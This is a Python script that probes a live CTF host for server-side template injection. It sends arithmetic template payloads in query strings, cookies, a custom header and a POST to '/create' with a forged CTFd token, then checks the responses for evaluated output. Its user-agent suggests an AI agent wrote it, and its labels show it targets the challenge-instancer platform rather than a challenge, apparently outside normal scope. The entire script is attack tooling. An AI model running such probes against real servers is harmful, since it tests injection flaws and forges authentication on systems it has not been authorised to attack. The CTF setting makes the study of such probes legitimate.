#!/usr/bin/env python3
import hashlib
import json
import re
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
OUT = ROOT / "instancer-reflection-ssti-probe"
BASE = "http://chal3.teagod.tech:8001"
UA = "codex-cucumber-instancer-reflection-ssti/08"
PAYLOADS = [
    "{{12345+67890}}",
    "${12345+67890}",
    "#{12345+67890}",
    "<%= 12345+67890 %>",
    "{{.}}",
    "{{print \"CODX08_EVAL\"}}",
]


def redact(text):
    if text is None:
        return text
    text = str(text)
    text = re.sub(r"NHNC\{[^}\r\n]{1,220}\}", "<redacted-flag-like>", text)
    return re.sub(r"([A-Za-z0-9_.=-]{36,})", lambda m: f"<redacted:{len(m.group(1))}>", text)


def request(label, method, path, body=None, headers=None):
    headers = {"User-Agent": UA, "Accept": "text/html,application/json,*/*", **(headers or {})}
    data = body
    if isinstance(body, str):
        data = body.encode()
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    start = time.time()
    try:
        with urllib.request.urlopen(req, timeout=12) as resp:
            raw = resp.read()
            status = resp.status
            hdrs = dict(resp.headers.items())
    except urllib.error.HTTPError as e:
        raw = e.read()
        status = e.code
        hdrs = dict(e.headers.items())
    except Exception as e:
        return {"label": label, "error": repr(e), "elapsed_ms": round((time.time() - start) * 1000, 2)}
    text = raw.decode("utf-8", "replace")
    return {
        "label": label,
        "status": status,
        "elapsed_ms": round((time.time() - start) * 1000, 2),
        "content_type": hdrs.get("Content-Type", ""),
        "headers": {k: redact(v) for k, v in hdrs.items() if k.lower() in ("content-type", "server", "set-cookie", "location")},
        "body_len": len(raw),
        "sha256": hashlib.sha256(raw).hexdigest(),
        "preview": redact(text[:900]),
        "body": text,
    }


def analyze(row, payload):
    body = row.get("body", "")
    lower = body.lower()
    return {
        "label": row.get("label"),
        "status": row.get("status"),
        "payload": payload,
        "reflected_raw": payload in body,
        "evaluated_80235": "80235" in body and payload not in body,
        "codx08_eval": "CODX08_EVAL" in body and payload not in body,
        "markers": [m for m in ("CTF-Instancer", "Invalid Token", "Captcha", "Internal server error") if m.lower() in lower],
        "preview": redact(body[:220]),
    }


def main():
    OUT.mkdir(parents=True, exist_ok=True)
    rows = []
    for payload in PAYLOADS:
        q = urllib.parse.urlencode({"q": payload, "name": payload, "error": payload})
        rows.append((payload, request("get-query-" + payload, "GET", "/?" + q)))

        cookie = "session=" + urllib.parse.quote(payload)
        rows.append((payload, request("get-cookie-" + payload, "GET", "/", headers={"Cookie": cookie})))

        fake_token = "ctfd_" + ("0" * 64)
        body = urllib.parse.urlencode({"token": fake_token, "note": payload, "name": payload})
        rows.append((payload, request("post-create-invalid-auth-" + payload, "POST", "/create", body=body, headers={"Content-Type": "application/x-www-form-urlencoded", "X-Codex-Probe": payload})))

    analyzed = [analyze(row, payload) for payload, row in rows]
    hits = [x for x in analyzed if x["reflected_raw"] or x["evaluated_80235"] or x["codx08_eval"] or x["status"] >= 500]
    safe_rows = []
    for payload, row in rows:
        row = {k: v for k, v in row.items() if k != "body"}
        row["payload"] = payload
        safe_rows.append(row)
    summary = {
        "started_at": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "surface": "reachable CTF-Instancer root/create template and error paths",
        "rows": safe_rows,
        "analysis": analyzed,
        "hits": hits,
    }
    out = OUT / ("summary-" + time.strftime("%Y%m%d-%H%M%S") + ".json")
    out.write_text(json.dumps(summary, indent=2, ensure_ascii=False))
    print(json.dumps({"summary": str(out.relative_to(ROOT)), "hits": hits}, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    main()
